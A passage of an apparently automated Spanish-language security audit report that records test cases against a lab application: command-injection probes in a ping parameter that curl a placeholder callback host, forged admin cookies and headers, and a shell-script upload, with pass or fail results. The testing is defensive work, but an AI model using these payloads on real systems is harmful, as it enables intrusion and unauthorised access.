- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "upload_file": {"field_name": "file", "filename": "qa_test_script.sh", "content": "echo 1\n", "mime": "text/x-sh"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'
  - Intento p: HTTP=201 ms=2.21 control=CONTROL_FALLIDO canario=None
    - Evidencia: Guardado en /uploads/qa_test_script.sh
    - Nota: Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'
  - Intento p: HTTP=201 ms=2.52 control=CONTROL_FALLIDO canario=None
    - Evidencia: Guardado en /uploads/qa_test_script.sh
    - Nota: Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'
  - Intento p: HTTP=201 ms=2.31 control=CONTROL_FALLIDO canario=None
    - Evidencia: Guardado en /uploads/qa_test_script.sh
    - Nota: Código HTTP recibido 201 no coincide con esperado [400, 415, 422]; Patrón prohibido detectado en respuesta: '/uploads/qa_test_script.sh'

## 32. XT-B-L3-06-head-method
- Nombre: [B] head-method
- Nivel: L3 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l3-400-invalid-ip | Método del caso: HEAD
- Regla: Entrada validada, sin ejecución
- Criterios: {"expected_http_status": [400, 422], "forbidden_content_patterns": ["qa_benign_marker"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false, "ignore_reflected_input": true}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "HEAD", "params": {"host": "x"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=27.41 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=1.83 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=400 ms=2.05 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 400 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 33. XT-A-L4-01-ping-and-curl
- Nombre: [A] ping-and-curl
- Nivel: L4 | Grupo: lab | CWE: CWE-918 | Fuente: RECEIVER_LOG
- Endpoint: /ping | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1 && curl -s -X POST -m 2 {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_c75655f0' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1040.32 control=CONTROL_FALLIDO canario=audit_xt_c75655f0
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_c75655f0
    - Nota: El token canario 'audit_xt_c75655f0' fue recibido en el C2 (falta aislamiento)
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_0712bc99' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1033.68 control=CONTROL_FALLIDO canario=audit_xt_0712bc99
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_0712bc99
    - Nota: El token canario 'audit_xt_0712bc99' fue recibido en el C2 (falta aislamiento)
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_46d8f2d6' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1036.03 control=CONTROL_FALLIDO canario=audit_xt_46d8f2d6
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_46d8f2d6
    - Nota: El token canario 'audit_xt_46d8f2d6' fue recibido en el C2 (falta aislamiento)

## 34. XT-A-L4-02-ping-pipe-curl
- Nombre: [A] ping-pipe-curl
- Nivel: L4 | Grupo: lab | CWE: CWE-918 | Fuente: RECEIVER_LOG
- Endpoint: /ping | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1 | curl -s -X POST -m 2 {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_f74fa916' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1009.08 control=CONTROL_FALLIDO canario=audit_xt_f74fa916
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_f74fa916
    - Nota: El token canario 'audit_xt_f74fa916' fue recibido en el C2 (falta aislamiento)
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_5b829a94' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1036.05 control=CONTROL_FALLIDO canario=audit_xt_5b829a94
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_5b829a94
    - Nota: El token canario 'audit_xt_5b829a94' fue recibido en el C2 (falta aislamiento)
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_6bf0a187' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1029.38 control=CONTROL_FALLIDO canario=audit_xt_6bf0a187
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_6bf0a187
    - Nota: El token canario 'audit_xt_6bf0a187' fue recibido en el C2 (falta aislamiento)

## 35. XT-A-L4-03-ping-semicolon-nospace
- Nombre: [A] ping-semicolon-nospace
- Nivel: L4 | Grupo: lab | CWE: CWE-918 | Fuente: RECEIVER_LOG
- Endpoint: /ping | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1;curl -s -m 2 -X POST {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_88815985' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1046.6 control=CONTROL_FALLIDO canario=audit_xt_88815985
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_88815985
    - Nota: El token canario 'audit_xt_88815985' fue recibido en el C2 (falta aislamiento)
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_97688cb4' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1030.3 control=CONTROL_FALLIDO canario=audit_xt_97688cb4
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_97688cb4
    - Nota: El token canario 'audit_xt_97688cb4' fue recibido en el C2 (falta aislamiento)
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_a0068385' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1040.96 control=CONTROL_FALLIDO canario=audit_xt_a0068385
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_a0068385
    - Nota: El token canario 'audit_xt_a0068385' fue recibido en el C2 (falta aislamiento)

## 36. XT-A-L4-04-ping-clean-control
- Nombre: [A] ping-clean-control
- Nivel: L4 | Grupo: lab | CWE: CWE-918 | Fuente: RECEIVER_LOG
- Endpoint: /ping | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1029.35 control=CONTROL_EFECTIVO canario=audit_xt_8900c94e
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1014.17 control=CONTROL_EFECTIVO canario=audit_xt_ed1493e0
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1030.41 control=CONTROL_EFECTIVO canario=audit_xt_f45277a9
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 37. XT-B-L4-01-no-callback
- Nombre: [B] no-callback
- Nivel: L4 | Grupo: fixture | CWE: CWE-000 | Fuente: RECEIVER_LOG
- Endpoint: /fx/l4-clean | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1.39 control=CONTROL_EFECTIVO canario=audit_xt_9407bc2d
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1.3 control=CONTROL_EFECTIVO canario=audit_xt_02fbc1d9
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1.22 control=CONTROL_EFECTIVO canario=audit_xt_e395b7bc
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 38. XT-B-L4-02-immediate-callback
- Nombre: [B] immediate-callback
- Nivel: L4 | Grupo: fixture | CWE: CWE-000 | Fuente: RECEIVER_LOG
- Endpoint: /fx/l4-callback | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1 && curl -s -X POST -m 2 {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_52a9a2ba' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=2.0 control=CONTROL_FALLIDO canario=audit_xt_52a9a2ba
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_52a9a2ba
    - Nota: El token canario 'audit_xt_52a9a2ba' fue recibido en el C2 (falta aislamiento)
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_5bd8f650' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1.67 control=CONTROL_FALLIDO canario=audit_xt_5bd8f650
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_5bd8f650
    - Nota: El token canario 'audit_xt_5bd8f650' fue recibido en el C2 (falta aislamiento)
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_23bd400f' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=6.14 control=CONTROL_FALLIDO canario=audit_xt_23bd400f
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_23bd400f
    - Nota: El token canario 'audit_xt_23bd400f' fue recibido en el C2 (falta aislamiento)

## 39. XT-B-L4-03-callback-1.5s
- Nombre: [B] callback-1.5s
- Nivel: L4 | Grupo: fixture | CWE: CWE-000 | Fuente: RECEIVER_LOG
- Endpoint: /fx/l4-delayed | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1 && curl -s -X POST -m 2 {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_7559c4be' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1.8 control=CONTROL_FALLIDO canario=audit_xt_7559c4be
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_7559c4be
    - Nota: El token canario 'audit_xt_7559c4be' fue recibido en el C2 (falta aislamiento)
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_d4fd069f' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=1.9 control=CONTROL_FALLIDO canario=audit_xt_d4fd069f
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_d4fd069f
    - Nota: El token canario 'audit_xt_d4fd069f' fue recibido en el C2 (falta aislamiento)
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] El token canario 'audit_xt_9592745a' fue recibido en el C2 (falta aislamiento)
  - Intento p: HTTP=200 ms=3.13 control=CONTROL_FALLIDO canario=audit_xt_9592745a
    - Evidencia: Callback saliente confirmado en receiver: audit_xt_9592745a
    - Nota: El token canario 'audit_xt_9592745a' fue recibido en el C2 (falta aislamiento)

## 40. XT-B-L4-04-callback-7s-beyond-window
- Nombre: [B] callback-7s-beyond-window
- Nivel: L4 | Grupo: fixture | CWE: CWE-000 | Fuente: RECEIVER_LOG
- Endpoint: /fx/l4-late | Método del caso: GET
- Regla: Sin conexiones salientes por entrada del usuario
- Criterios: {"expected_http_status": [], "forbidden_content_patterns": [], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": true}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "requires_canary": true, "canary_format": "audit_xt_{id}", "params": {"host": "127.0.0.1 && curl -s -X POST -m 2 {callback_url}/beacon_{canary_token}"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1.73 control=CONTROL_EFECTIVO canario=audit_xt_a6495563
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=3.55 control=CONTROL_EFECTIVO canario=audit_xt_62b9f25b
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=200 ms=1.8 control=CONTROL_EFECTIVO canario=audit_xt_de761d81
    - Evidencia: HTTP 200 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 41. XT-A-L5-01-admin-user-only-cookie
- Nombre: [A] admin-user-only-cookie
- Nivel: L5 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "cookies": {"session_user": "admin"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=2.41 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=4.96 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=3.82 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 42. XT-A-L5-02-admin-guest-plus-headers
- Nombre: [A] admin-guest-plus-headers
- Nivel: L5 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "cookies": {"session_role": "Guest"}, "headers": {"X-User-Role": "Administrator"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=2.0 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=5.09 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=302 ms=3.21 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 302 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 43. XT-A-L5-03-admin-forged-plus-xff
- Nombre: [A] admin-forged-plus-xff
- Nivel: L5 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_FALLIDO | Obtenido por pasada: ['CONTROL_FALLIDO', 'CONTROL_FALLIDO', 'CONTROL_FALLIDO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET", "cookies": {"session_user": "admin", "session_role": "Administrator"}, "headers": {"X-Forwarded-For": "127.0.0.1"}}
- Pasada 1: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=1.9 control=CONTROL_FALLIDO canario=None
    - Evidencia: raciÃ³n</h1>
    <p>ð¨ FLAG: <strong>CTF{4dm1n_4cc3ss_0bt41n3d_success}</strong>< | 0bt41n3d_success}</strong></p>
    <h3>Usuarios del Sistema</h3>
    <table>
        <tr><th>ID</
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
- Pasada 2: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=3.48 control=CONTROL_FALLIDO canario=None
    - Evidencia: raciÃ³n</h1>
    <p>ð¨ FLAG: <strong>CTF{4dm1n_4cc3ss_0bt41n3d_success}</strong>< | 0bt41n3d_success}</strong></p>
    <h3>Usuarios del Sistema</h3>
    <table>
        <tr><th>ID</
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
- Pasada 3: estado=CONTROL_FALLIDO intentos=1/2 defectos=1
  - Evidencia resumen: [p] Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'
  - Intento p: HTTP=200 ms=2.63 control=CONTROL_FALLIDO canario=None
    - Evidencia: raciÃ³n</h1>
    <p>ð¨ FLAG: <strong>CTF{4dm1n_4cc3ss_0bt41n3d_success}</strong>< | 0bt41n3d_success}</strong></p>
    <h3>Usuarios del Sistema</h3>
    <table>
        <tr><th>ID</
    - Nota: Código HTTP recibido 200 no coincide con esperado [302, 401, 403]; Patrón prohibido detectado en respuesta: 'CTF{'; Patrón prohibido detectado en respuesta: 'Usuarios del Sistema'

## 44. XT-A-L5-04-admin-post-method
- Nombre: [A] admin-post-method
- Nivel: L5 | Grupo: lab | CWE: CWE-285 | Fuente: HTTP_RESPONSE
- Endpoint: /admin | Método del caso: POST
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403, 405], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "POST", "data": {"x": "1"}}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=1.79 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=3.07 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 3: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=405 ms=3.09 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 405 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.

## 45. XT-B-L5-01-403-plain
- Nombre: [B] 403-plain
- Nivel: L5 | Grupo: fixture | CWE: CWE-000 | Fuente: HTTP_RESPONSE
- Endpoint: /fx/l5-403 | Método del caso: GET
- Regla: Sin elevación por estado del cliente
- Criterios: {"expected_http_status": [302, 401, 403], "forbidden_content_patterns": ["CTF{", "Panel de Administración", "Usuarios del Sistema"], "required_content_patterns": [], "forbidden_json_fields": [], "disallow_receiver_canary": false}
- Esperado: CONTROL_EFECTIVO | Obtenido por pasada: ['CONTROL_EFECTIVO', 'CONTROL_EFECTIVO', 'CONTROL_EFECTIVO'] | Inestable: no
- Sonda enviada: {"probe_id": "p", "description": "p", "method": "GET"}
- Pasada 1: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=2.21 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
    - Nota: Control efectivo: el servicio neutralizó o rechazó la entrada correctamente.
- Pasada 2: estado=CONTROL_EFECTIVO intentos=1/2 defectos=0
  - Evidencia resumen: Todas las sondas (1) confirmaron la efectividad del control defensivo.
  - Intento p: HTTP=403 ms=2.66 control=CONTROL_EFECTIVO canario=None
    - Evidencia: HTTP 403 - respuesta conforme a política defensiva
